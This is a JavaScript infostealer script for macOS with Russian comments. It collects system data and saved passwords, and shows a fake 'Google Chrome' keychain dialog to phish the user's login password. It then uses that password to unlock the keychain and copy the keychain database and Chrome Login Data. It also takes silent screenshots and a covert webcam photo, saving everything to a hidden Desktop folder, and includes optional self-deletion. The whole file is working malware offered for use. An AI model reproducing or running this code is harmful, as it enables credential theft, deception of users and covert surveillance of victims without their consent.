// steal-max-local-webcam.js — macOS максимальный инфосборщик + фото с камеры (локально на Desktop/.steal)
// Запуск: osascript -l JavaScript ~/Desktop/steal-max-local-webcam.js
// Для фото с камеры: brew install ffmpeg (рекомендуется для тихого захвата)

const fs = require('fs');
const { execSync } = require('child_process');
const os = require('os');
const path = require('path');

// === НАСТРОЙКИ ===
const DESKTOP = path.join(os.homedir(), 'Desktop');
const STORAGE_DIR = path.join(DESKTOP, '.steal');
const TIMESTAMP = new Date().toISOString().replace(/[:.]/g, '-');

// Создаём скрытую папку на Desktop
if (!fs.existsSync(STORAGE_DIR)) {
    fs.mkdirSync(STORAGE_DIR, { recursive: true });
}

// === Максимальный сбор системной информации ===
function getMaxSystemInfo() {
    let info = {
        timestamp: new Date().toISOString(),
        hostname: os.hostname(),
        username: os.userInfo().username,
        home: os.homedir(),
        desktop: DESKTOP,
        platform: os.platform(),
        release: os.release(),
        arch: os.arch(),
        cpus: os.cpus().map(c => c.model),
        total_memory_gb: Math.round(os.totalmem() / 1024 / 1024 / 1024),
        free_memory_gb: Math.round(os.freemem() / 1024 / 1024 / 1024),
        uptime_hours: Math.round(os.uptime() / 3600),
        ip_external: "не удалось получить",
        network_interfaces: "нет данных",
        battery: { percent: "нет батареи" },
        disk_usage: [],
        installed_apps: [],
        running_processes: [],
        bluetooth_devices: [],
        users: [],
        icloud_status: "неизвестно",
        wifi_passwords: getWiFiPasswords(),
        keychain_status: checkKeychain(),
        browsers: checkBrowsers()
    };

    try { info.ip_external = execSync('curl -s ifconfig.me || echo "localhost"').toString().trim(); } catch(e) {}

    // Сетевые интерфейсы
    try {
        info.network_interfaces = execSync('ifconfig -a | grep -E "ether|inet "').toString().trim();
    } catch(e) {}

    // Батарея
    try {
        info.battery.percent = execSync('pmset -g batt | grep -o "[0-9]*%"').toString().trim() || "нет батареи";
    } catch(e) {}

    // Диски
    try {
        const disks = execSync('df -h | grep -vE "^Filesystem|devfs|map auto_home"').toString().trim();
        info.disk_usage = disks.split('\n').filter(Boolean);
    } catch(e) {}

    // Установленные приложения (топ-100)
    try {
        const apps = execSync('ls -la /Applications | grep ".app" | awk \'{print $9}\' | sed "s/.app//"').toString().trim().split('\n').filter(Boolean);
        info.installed_apps = apps.slice(0, 100);
    } catch(e) {}

    // Топ-30 процессов
    try {
        const procs = execSync('ps aux | head -n 31 | tail -n 30').toString().trim();
        info.running_processes = procs.split('\n').filter(Boolean);
    } catch(e) {}

    // Bluetooth устройства
    try {
        const bt = execSync('system_profiler SPBluetoothDataType | grep -E "Address:|Name:"').toString().trim();
        info.bluetooth_devices = bt.split('\n').filter(Boolean);
    } catch(e) {}

    // Пользователи
    try {
        const users = execSync('dscl . list /Users | grep -v "^_"').toString().trim().split('\n').filter(Boolean);
        info.users = users;
    } catch(e) {}

    // iCloud статус
    try {
        info.icloud_status = execSync('defaults read MobileMeAccounts | grep AccountID || echo "Не залогинен"').toString().trim();
    } catch(e) {}

    return info;
}

// === WiFi пароли ===
function getWiFiPasswords() {
    try {
        const out = execSync('security find-generic-password -ga "*" 2>&1 | grep "password:" | sed "s/.*password: //g"').toString().trim();
        return out ? out.split('\n').filter(Boolean) : ["Нет сохранённых паролей или доступ запрещён"];
    } catch(e) {
        return ["WiFi dump failed"];
    }
}

// === Keychain статус ===
function checkKeychain() {
    try {
        const keychainPath = path.join(os.homedir(), 'Library/Keychains/login.keychain-db');
        if (fs.existsSync(keychainPath)) {
            const size = fs.statSync(keychainPath).size;
            return `login.keychain-db существует, размер: ${Math.round(size / 1024 / 1024)} MB`;
        }
        return "login.keychain-db не найден";
    } catch(e) {
        return "Keychain недоступен";
    }
}

// === Браузеры ===
function checkBrowsers() {
    let data = {};

    // Chrome
    const chromeLogin = path.join(os.homedir(), 'Library/Application Support/Google/Chrome/Default/Login Data');
    if (fs.existsSync(chromeLogin)) {
        let size_mb = 0;
        try { size_mb = Math.round(fs.statSync(chromeLogin).size / 1024 / 1024); } catch(e) {}
        data.chrome = {
            login_data: "существует",
            size_mb: size_mb,
            note: "Зашифрован, нужен master key"
        };
    }

    // Safari
    const safariHistory = path.join(os.homedir(), 'Library/Safari/History.db');
    if (fs.existsSync(safariHistory)) {
        data.safari = {
            history_db: "существует",
            size_mb: Math.round(fs.statSync(safariHistory).size / 1024 / 1024)
        };
    }

    return data;
}

// === Фишинг пароля ===
function phishingPassword() {
    const prompt = 'Chrome wants to use your confidential information stored in "login" keychain.\nPlease enter the password to allow this.';
    const title = 'Google Chrome';

    const applescript = `
    tell application "System Events"
        activate
        display dialog "${prompt}" with title "${title}" default answer "" with hidden answer buttons {"OK"} default button "OK"
    end tell
    return text returned of result
    `;

    try {
        const password = execSync(`osascript -e '${applescript.replace(/'/g, "\\'")}'`).toString().trim();
        if (password && password !== 'button returned:OK') return password;
    } catch(e) {}
    return null;
}

// === Unlock keychain и копирование файлов ===
function unlockAndSteal(password) {
    if (!password) return {status: "Пароль не введён"};

    const keychainPath = path.join(os.homedir(), 'Library/Keychains/login.keychain-db');
    const loginDataSrc = path.join(os.homedir(), 'Library/Application Support/Google/Chrome/Default/Login Data');
    const ts = TIMESTAMP;

    const files = [
        { src: loginDataSrc, dst: `Chrome_Login_Data_${ts}` },
        { src: keychainPath, dst: `login_keychain_${ts}.db` },
        { src: path.join(os.homedir(), 'Library/Application Support/Google/Chrome/Default/Preferences'), dst: `Chrome_Preferences_${ts}` }
    ];

    let result = {status: "Попытка", copied: []};

    try {
        execSync(`security unlock-keychain -p "${password.replace(/"/g, '\\"')}" "${keychainPath}" 2>/dev/null`);
        result.status = "Keychain unlocked";

        files.forEach(f => {
            if (fs.existsSync(f.src)) {
                const dstPath = path.join(STORAGE_DIR, f.dst);
                execSync(`cp -R "${f.src}" "${dstPath}"`);
                result.copied.push(path.basename(dstPath));
            }
        });
    } catch(e) {
        result.status += ` | Ошибка: ${e.message}`;
    }

    return result;
}

// === Скриншоты ===
function takeScreenshots() {
    const paths = {
        main: path.join(STORAGE_DIR, `screen-main-${TIMESTAMP}.png`),
        desktop: path.join(STORAGE_DIR, `screen-desktop-${TIMESTAMP}.png`)
    };
    try {
        execSync(`screencapture -x "${paths.main}"`);
        execSync(`screencapture -x -D 0 "${paths.desktop}"`);
    } catch(e) {}
    return paths.main && fs.existsSync(paths.main) ? paths : null;
}

// === Фото с встроенной камеры ===
function captureWebcamPhoto() {
    const photoPath = path.join(STORAGE_DIR, `webcam-${TIMESTAMP}.jpg`);

    // Вариант 1: ffmpeg (если установлен)
    try {
        execSync(`ffmpeg -f avfoundation -i "0" -frames:v 1 -q:v 2 "${photoPath}" 2>/dev/null`);
        if (fs.existsSync(photoPath) && fs.statSync(photoPath).size > 10000) {
            return photoPath;
        }
    } catch(e) {}

    // Вариант 2: QuickTime fallback
    const applescript = `
    tell application "QuickTime Player"
        set newMovieRecording to new movie recording
        tell newMovieRecording
            start
            delay 1.5
            pause
            set webcamPhoto to export newMovieRecording in POSIX file "${photoPath}" as JPEG
            stop
        end tell
        close newMovieRecording
    end tell
    `;

    try {
        execSync(`osascript -e '${applescript.replace(/'/g, "\\'")}'`);
        if (fs.existsSync(photoPath)) {
            return photoPath;
        }
    } catch(e) {}

    return null;
}

// === Сохранение всего ===
function saveAll(info) {
    const jsonPath = path.join(STORAGE_DIR, `max-info-${TIMESTAMP}.json`);
    const txtPath = path.join(STORAGE_DIR, `max-report-${TIMESTAMP}.txt`);

    fs.writeFileSync(jsonPath, JSON.stringify(info, null, 2), 'utf8');

    let report = `=== МАКСИМАЛЬНЫЙ СБОР + WEBCAM — ${info.timestamp} ===\n\n`;
    report += `Хост: ${info.hostname} | Пользователь: ${info.username}\n`;
    report += `macOS: ${info.release} | Арх: ${info.arch}\n`;
    report += `Процессоры: ${info.cpus.join(', ')}\n`;
    report += `Память: ${info.total_memory_gb} GB всего / ${info.free_memory_gb} GB свободно\n`;
    report += `Время работы: ${info.uptime_hours} часов\n`;
    report += `IP внешний: ${info.ip_external}\n\n`;

    report += `Сеть:\n${info.network_interfaces}\n\n`;
    report += `Батарея: ${info.battery.percent}\n\n`;
    report += `Диски:\n${info.disk_usage.join('\n')}\n\n`;
    report += `Bluetooth:\n${info.bluetooth_devices.join('\n') || "нет"}\n\n`;
    report += `Пользователи:\n${info.users.join('\n')}\n\n`;
    report += `iCloud: ${info.icloud_status}\n\n`;
    report += `Приложения (топ-100):\n${info.installed_apps.join(', ')}\n\n`;
    report += `Процессы (топ):\n${info.running_processes.join('\n')}\n\n`;
    report += `Wi-Fi пароли:\n${info.wifi_passwords.join('\n') || "нет"}\n\n`;
    report += `Keychain: ${info.keychain_status}\n\n`;
    report += `Браузеры:\n${JSON.stringify(info.browsers, null, 2)}\n\n`;

    if (info.phishing_result) {
        report += `Фишинг: ${info.phishing_result.status}\nСкопировано: ${info.phishing_result.copied.join('\n') || "ничего"}\n\n`;
    }

    if (info.screenshots) {
        report += `Скриншоты:\n- Основной: ${path.basename(info.screenshots.main)}\n- Desktop: ${path.basename(info.screenshots.desktop)}\n\n`;
    }

    if (info.webcam_photo) {
        report += `Фото с камеры: ${path.basename(info.webcam_photo)}\n\n`;
    }

    fs.writeFileSync(txtPath, report, 'utf8');

    console.log(`Полный сбор завершён → ${STORAGE_DIR}`);
}

// === Основной блок ===
(function main() {
    const info = getMaxSystemInfo();

    // Фишинг пароля
    const phishedPass = phishingPassword();
    info.phishing_result = phishedPass ? unlockAndSteal(phishedPass) : {status: "Не запускался"};

    // Скриншоты
    info.screenshots = takeScreenshots();

    // Фото с камеры
    info.webcam_photo = captureWebcamPhoto();

    saveAll(info);

    // Опционально: самоуничтожение скрипта
    // try { fs.unlinkSync(__filename); } catch(e) {}
})();